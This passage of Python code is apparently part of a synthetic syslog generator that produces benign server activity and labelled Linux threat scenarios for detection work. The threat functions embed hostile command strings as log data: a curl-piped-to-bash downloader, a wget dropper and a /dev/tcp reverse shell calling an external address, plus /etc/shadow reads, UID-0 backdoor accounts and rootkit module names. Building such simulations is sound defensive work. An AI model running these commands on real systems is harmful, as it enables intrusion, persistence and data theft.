                                     dst_mac="01:00:5e:00:00:01"))
    return seq.lines()


def _ntp_sources(config):
    """The site DCs the servers sync time from: (ip, fqdn)."""
    domain = _conf(config).get("ad_domain", "corp.examplecorp.local")
    dcs = [(h["ip"], f"{n.lower()}.{domain}")
           for n, h in sorted((config.get("domain_controller_hosts") or {}).items())
           if isinstance(h, dict) and h.get("site") == "Columbus" and h.get("ip")]
    return dcs or [("10.0.10.10", f"dc01.{domain}")]


def _b_chrony(config, ctx):
    """chronyd switches to another DC as its time source."""
    host = random.choice(_hosts(config))
    ip, fqdn = random.choice(_ntp_sources(config))
    seq = _Seq(host)
    seq.add(_DAEMON, _INFO, f"chronyd[{_stable('chronyd:' + host['hostname'], 600, 1400)}]",
            f"Selected source {ip} ({fqdn})")
    return seq.lines()


# (generator, weight, human-driven)
_BENIGN_MIX = [
    (_b_admin_session, 30, True),
    (_b_ansible, 14, False),
    (_b_deploy, 8, True),
    (_b_backup, 3, False),
    (_b_cron, 30, False),
    (_b_partner_sftp, 6, True),
    (_b_internet_noise, 9, False),
    (_b_systemd_timer, 10, False),
    (_b_ufw_noise, 3, False),
    (_b_chrony, 1, False),
]


def _benign(config, ctx):
    """Human-driven events follow office hours (activity_weight); machine events run
    around the clock and carry the nights."""
    human_ok = random.random() <= activity_weight()
    pool = [(f, w) for f, w, human in _BENIGN_MIX if human_ok or not human]
    fn = random.choices([f for f, _ in pool], weights=[w for _, w in pool], k=1)[0]
    return fn(config, ctx)


# ── Threats ──────────────────────────────────────────────────────────────────────

def _attacker(kind, n=3):
    """One of a few recurring attacker addresses per threat kind, so the same source
    comes back across episodes the way real scanning infrastructure does."""
    return rare_external_ip(f"linux-{kind}:{random.randrange(n)}")


def _ssh_fail(seq, user, src, pid, port, invalid=False):
    fac = _sshd_fac(seq.host)
    if invalid:
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Invalid user {user} from {src} port {port}")
        seq.add(_AUTHPRIV, _NOTICE, f"sshd[{pid}]", "pam_unix(sshd:auth): check pass; user unknown")
    seq.add(_AUTHPRIV, _NOTICE, f"sshd[{pid}]",
            f"pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh "
            f"ruser= rhost={src}" + ("" if invalid else f"  user={user}"))
    seq.add(fac, _INFO, f"sshd[{pid}]",
            f"Failed password for {'invalid user ' if invalid else ''}{user} from {src} port {port} ssh2")


def _t_ssh_brute_force(config, ctx):
    """Repeated password guesses against the internet-facing SFTP server from one source,
    in connections of up to six tries (MaxAuthTries), then usually a partner account falls."""
    host = random.choice(_exposed_hosts(config))
    src = _attacker("brute")
    seq = _Seq(host)
    fac = _sshd_fac(host)
    partner = random.choice(_partners(config))
    targets = ["root", "root", partner, "admin"]
    remaining = random.randint(12, 24)
    ufw = _UfwLimit(seq, src)
    while remaining > 0:
        pid, port = _pid(), _port()
        if not ufw.connect(port):
            seq.gap(1, 3)              # the client's SYN retry
            continue
        user = random.choice(targets)
        tries = min(remaining, 6)
        for _ in range(tries):
            _ssh_fail(seq, user, src, pid, port, invalid=user == "admin")
            seq.gap(1.5, 4)
        if tries == 6:
            label = "invalid user" if user == "admin" else "authenticating user"
            seq.add(fac, _ERR, f"sshd[{pid}]",
                    f"error: maximum authentication attempts exceeded for {'invalid user ' if user == 'admin' else ''}"
                    f"{user} from {src} port {port} ssh2 [preauth]")
            seq.add(fac, _INFO, f"sshd[{pid}]",
                    f"Disconnecting {label} {user} {src} port {port}: Too many authentication failures [preauth]")
            seq.add(_AUTHPRIV, _NOTICE, f"sshd[{pid}]",
                    f"PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost={src}"
                    + ("" if user == "admin" else f"  user={user}"))
        else:
            seq.add(fac, _INFO, f"sshd[{pid}]",
                    f"Connection closed by authenticating user {user} {src} port {port} [preauth]")
        remaining -= tries
        seq.gap(2, 15)
    if random.random() < 0.65:
        pid, port = _pid(), _port()
        while not ufw.connect(port):
            seq.gap(3, 8)
        _ssh_fail(seq, partner, src, pid, port)
        seq.gap(2, 5)
        _ssh_open(seq, partner, src, "password", pid, port)
        seq.add(fac, _INFO, f"sshd[{pid}]", f"subsystem request for sftp by user {partner}")
    return seq.lines()


_SPRAY_USERS = ("admin", "test", "user", "ubuntu", "oracle", "postgres", "git", "ftpuser",
                "guest", "pi", "jenkins", "hadoop", "minecraft", "steam", "support", "ansible",
                "deploy", "backup", "mysql", "nagios", "www-data", "centos", "ec2-user", "debian",
                "tomcat", "elastic", "sftp", "dev", "vagrant", "zabbix", "es", "ts3", "solr")


def _t_ssh_user_spray(config, ctx):
    """One source walks a list of common account names: every one is unknown, none lands."""
    host = random.choice(_exposed_hosts(config))
    src = _attacker("spray")
    seq = _Seq(host)
    fac = _sshd_fac(host)
    ufw = _UfwLimit(seq, src)
    for user in random.sample(_SPRAY_USERS, k=random.randint(15, 30)):
        pid, port = _pid(), _port()
        if not ufw.connect(port):      # dropped by ufw limit: this name never reaches sshd
            seq.gap(1, 8)
            continue
        _ssh_fail(seq, user, src, pid, port, invalid=True)
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Connection closed by invalid user {user} {src} port {port} [preauth]")
        seq.gap(1, 8)
    return seq.lines()


def _t_root_ssh_external(config, ctx):
    """root signs in with a password from the internet: PermitRootLogin left on."""
    host = random.choice(_exposed_hosts(config))
    src = _attacker("root", n=2)
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, "root", src, "password", pid, port)
    seq.gap(30, 600)
    _ssh_close(seq, "root", src, pid, port, sid)
    return seq.lines()


def _human_session(config, ctx, any_host=False):
    """(seq, user, src, pid, port, sid, tty) for a person signed in to one of their servers
    (any server when any_host: someone outside their usual set)."""
    user, src = _person(config, ctx)
    hosts = _hosts(config) if any_host else (_user_hosts(config, ctx, user) or _hosts(config))
    host = random.choice([h for h in hosts if not h.get("exposed")] or hosts)
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, user, src, _auth_method(user), pid, port, key=_key(user))
    return seq, user, src, pid, port, sid, random.randint(0, 3)


def _t_sudo_brute(config, ctx):
    """Wrong sudo passwords, round after round: 3 incorrect password attempts each."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    uid = _uid(user)
    for _ in range(random.randint(2, 4)):
        seq.gap(5, 40)
        for _ in range(3):
            seq.add(_AUTHPRIV, _NOTICE, "sudo",
                    f"pam_unix(sudo:auth): authentication failure; logname={user} uid={uid} euid=0 "
                    f"tty=/dev/pts/{tty} ruser={user} rhost=  user={user}")
            seq.gap(2, 6)
        seq.add(_AUTHPRIV, _ALERT, "sudo",
                f"   {user} : 3 incorrect password attempts ; TTY=pts/{tty} ; PWD={_home(user)} ; "
                f"USER=root ; COMMAND=/bin/bash")
    return seq.lines()


_SHELL_COMMANDS = ("/bin/bash", "/usr/bin/su -", "/usr/bin/cat /etc/shadow",
                   "/usr/bin/vi /etc/sudoers", "/usr/bin/find / -perm -4000 -type f",
                   "/usr/bin/python3 -c import pty;pty.spawn(\"/bin/bash\")")


def _t_sudo_shell(config, ctx):
    """A root shell or a read of /etc/shadow. Sometimes on a server outside the person's
    usual set, where sudo refuses: user NOT in sudoers."""
    refused = random.random() < 0.35
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx, any_host=refused)
    cmd = random.choice(_SHELL_COMMANDS)
    seq.gap(10, 90)
    if refused:
        seq.add(_AUTHPRIV, _ALERT, "sudo",
                f"   {user} : user NOT in sudoers ; TTY=pts/{tty} ; PWD={_home(user)} ; "
                f"USER=root ; COMMAND={cmd}")
    else:
        _sudo(seq, user, cmd, tty=tty, pwd="/tmp")
    return seq.lines()


def _lateral_source(config, ctx, host, exclude):
    """Where a planted credential is used from: the internet for an exposed server, else
    another employee's computer (the attacker's foothold)."""
    if host.get("exposed"):
        return rare_external_ip()
    for _ in range(5):
        info = correlated_or_random_user(ctx, prob=0) if ctx else None
        ip = (info or {}).get("ip")
        if ip and ip != exclude:
            return ip
    return mgmt_plane.admin_source(config)


def _t_authorized_keys(config, ctx):
    """A key appended to root's authorized_keys through sudo, then root signs in with it
    from somewhere else."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    seq.gap(20, 120)
    _sudo(seq, user, "/usr/bin/tee -a /root/.ssh/authorized_keys", tty=tty)
    _audit(seq, "/root/.ssh/authorized_keys", "sshd_keys", _uid(user), "tee", "/usr/bin/tee",
           ses=sid % 10000)
    seq.gap(0.2, 2)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    seq.gap(120, 1800)
    src2 = _lateral_source(config, ctx, seq.host, src)
    pid2, port2 = _pid(), _port()
    _ssh_open(seq, "root", src2, "publickey", pid2, port2,
              key=_key("root", seed=f"planted:{random.random()}"))
    return seq.lines()


_DROPPERS = ("/tmp/.X11-unix/.s", "/var/tmp/.cache/kworkerd", "/dev/shm/.dbus", "/tmp/.ICE-unix/sshd")


def _t_cron_persistence(config, ctx):
    """root's crontab edited through sudo, and the new job runs at the next minute: a
    downloader piped to a shell."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    seq.gap(20, 120)
    _sudo(seq, user, "/usr/bin/crontab -u root -e", tty=tty)
    cpid = _pid()
    for verb in ("BEGIN EDIT", "REPLACE", "END EDIT"):
        seq.add(_CRON, _INFO, f"crontab[{cpid}]", f"(root) {verb} (root)")
        seq.gap(3, 30)
    spool = "/var/spool/cron/root" if _rhel(seq.host) else "/var/spool/cron/crontabs/root"
    _audit(seq, spool, "cron", _uid(user), "crontab", "/usr/bin/crontab", ses=sid % 10000,
           nametype="CREATE")
    _sudo_end(seq)
    seq.gap(10, 60)
    _ssh_close(seq, user, src, pid, port, sid)
    seq.gap(20, 70)
    c2 = rare_external_ip()
    drop = random.choice(_DROPPERS)
    cmd = random.choice((
        f"/bin/bash -c 'curl -fsSL http://{c2}:8080/u.sh | bash' >/dev/null 2>&1",
        f"wget -q -O {drop} http://{c2}/k && chmod +x {drop} && {drop}",
        f"/bin/sh -c 'bash -i >& /dev/tcp/{c2}/443 0>&1'",
    ))
    _cron_run(seq, cmd)
    return seq.lines()


_BACKDOOR_NAMES = ("sysadm", "supp0rt", "svc-maint", "backup2", "ops_admin", "dbsync",
                   "systemd-net", "nagios2", "it_helpdesk", "updater", "mysql_bk", "tomcat8",
                   "devops01", "sshadm", "lxadmin", "cloudsvc", "monitor1", "sys-update")


def _t_user_backdoor(config, ctx):
    """A local account created through sudo, either in the sudo/wheel group or with UID 0,
    given a password, and then used to sign in."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    host = seq.host
    name = random.choice(_BACKDOOR_NAMES)
    admin_group = "wheel" if _rhel(host) else "sudo"
    uid0 = random.random() < 0.35
    upid = _pid()
    new_id = random.randint(1004, 1012)
    seq.gap(20, 120)
    if uid0:
        _sudo(seq, user, f"/usr/sbin/useradd -o -u 0 -g 0 -M -d /root -s /bin/bash {name}", tty=tty)
        seq.add(_AUTH, _INFO, f"useradd[{upid}]",
                f"new user: name={name}, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/{tty}")
    else:
        _sudo(seq, user, f"/usr/sbin/useradd -m -s /bin/bash -G {admin_group} {name}", tty=tty)
        seq.add(_AUTH, _INFO, f"useradd[{upid}]", f"new group: name={name}, GID={new_id}")
        seq.add(_AUTH, _INFO, f"useradd[{upid}]",
                f"new user: name={name}, UID={new_id}, GID={new_id}, home=/home/{name}, "
                f"shell=/bin/bash, from=/dev/pts/{tty}")
        seq.add(_AUTH, _INFO, f"useradd[{upid}]", f"add '{name}' to group '{admin_group}'")
        seq.add(_AUTH, _INFO, f"useradd[{upid}]", f"add '{name}' to shadow group '{admin_group}'")
    _sudo_end(seq)
    seq.gap(5, 40)
    _sudo(seq, user, f"/usr/bin/passwd {name}", tty=tty)
    seq.gap(5, 20)
    seq.add(_AUTHPRIV, _NOTICE, f"passwd[{_pid()}]", f"pam_unix(passwd:chauthtok): password changed for {name}")
    _sudo_end(seq)
    seq.gap(10, 60)
    _ssh_close(seq, user, src, pid, port, sid)
    if random.random() < 0.7:
        seq.gap(60, 1800)
        src2 = _lateral_source(config, ctx, host, src)
        _ssh_open(seq, name, src2, "password", _pid(), _port(), uid=0 if uid0 else new_id)
    return seq.lines()


_ROOTKIT_MODULES = ("diamorphine", "reptile_module", "kovid", "nfnetlink_xt", "vmw_vsock_ext",
                    "ext4_cache", "bpf_helper", "snd_hda_ext", "pcspkr2", "xt_audit")


def _t_kernel_module_load(config, ctx):
    """An unsigned out-of-tree kernel module loaded through sudo from /tmp: the classic
    LKM rootkit step. The kernel taints itself and says so."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    name = random.choice(_ROOTKIT_MODULES)
    path = f"/tmp/.{random.choice(('mod', 'km', 'x', 'cache'))}/{name}.ko"
    seq.gap(20, 180)
    _sudo(seq, user, f"/usr/sbin/insmod {path}", tty=tty)
    _audit(seq, path, "modules", _uid(user), "insmod", "/usr/bin/kmod", ses=sid % 10000, syscall=313)
    seq.gap(0.05, 0.4)
    _kernel(seq, _WARNING, f"{name}: loading out-of-tree module taints kernel.")
    _kernel(seq, _NOTICE, f"{name}: module verification failed: signature and/or required key "
                          f"missing - tainting kernel")
    seq.gap(0.2, 2)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _promisc_line(host, entered):
    """Kernel 6.x (Ubuntu 24.04) logs it through netdev_info with the driver and PCI
    address; 5.14 (RHEL 9) still says 'device <if> entered promiscuous mode'."""
    state = "entered" if entered else "left"
    if _rhel(host):
        return f"device {_iface(host)} {state} promiscuous mode"
    return f"vmxnet3 0000:0b:00.0 {_iface(host)}: {state} promiscuous mode"


def _t_promiscuous_sniff(config, ctx):
    """A packet capture of authentication traffic (Kerberos, LDAP, the DB port) to a hidden
    file: the NIC enters promiscuous mode, and leaves it when the capture stops."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    host = seq.host
    filt = random.choice(("port 88 or port 389", "port 5432", "port 21 or port 23 or port 110",
                          "tcp port 389 or tcp port 636"))
    out = random.choice(("/tmp/.cap.pcap", "/dev/shm/.d", "/var/tmp/.x11.pcap"))
    seq.gap(20, 180)
    _sudo(seq, user, f"/usr/bin/tcpdump -i {_iface(host)} -s 0 -w {out} {filt}", tty=tty)
    seq.gap(0.05, 0.3)
    _kernel(seq, _INFO, _promisc_line(host, True))
    seq.gap(60, 1200)
    _kernel(seq, _INFO, _promisc_line(host, False))
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


_THREAT_FUNCS = {
    "wip_ssh_brute_force":   _t_ssh_brute_force,
    "wip_ssh_user_spray":    _t_ssh_user_spray,
    "wip_root_ssh_external": _t_root_ssh_external,
    "wip_sudo_brute":        _t_sudo_brute,
    "wip_sudo_shell":        _t_sudo_shell,
    "wip_authorized_keys":   _t_authorized_keys,
    "wip_cron_persistence":  _t_cron_persistence,
    "wip_user_backdoor":     _t_user_backdoor,
    "wip_kernel_module_load": _t_kernel_module_load,
    "wip_promiscuous_sniff": _t_promiscuous_sniff,
}


def _generate_threat_log(config, ctx, forced_event=None):
    """(lines, event_name), so the dashboard counts the threat."""
    if forced_event:
        fn = _THREAT_FUNCS.get(forced_event)
        return (fn(config, ctx), forced_event) if fn else None
    choice = random.choices([t["event"] for t in _THREATS],
                            weights=[t["weight"] for t in _THREATS], k=1)[0]
    return _THREAT_FUNCS[choice](config, ctx), choice


def _get_threat_interval(threat_level, config):
    """Seconds between threats for *threat_level* (threat_generation_levels)."""
    val = config.get("threat_generation_levels", {}).get(threat_level, 0)
    if isinstance(val, dict):
        val = val.get("seconds", 0)
    try:
        return float(val)
    except (TypeError, ValueError):
        return 0


def generate_log(config, scenario=None, threat_level="Realistic", benign_only=False,
                 context=None, scenario_event=None):
    """One burst of syslog lines from one server (a list), or (lines, threat) for a threat.
    Paced like ESXi: one threat per threat_generation_levels interval; Insane makes most
    calls a threat; Benign Traffic Only never returns one."""
    global last_threat_event_time
    ctx = (context or {}).get("session_context")

    if scenario:
        scenario_event = scenario if isinstance(scenario, str) else scenario.get("name", "")
    if scenario_event:
        return _generate_threat_log(config, ctx, forced_event=scenario_event)

    if benign_only or threat_level == "Benign Traffic Only":
        return _benign(config, ctx)

    if threat_level == "Insane" and random.random() < 0.8:
        return _generate_threat_log(config, ctx)

    interval = _get_threat_interval(threat_level, config)
    now = time.time()
    if interval > 0 and (now - last_threat_event_time) > interval:
        last_threat_event_time = now
        return _generate_threat_log(config, ctx)

    return _benign(config, ctx)
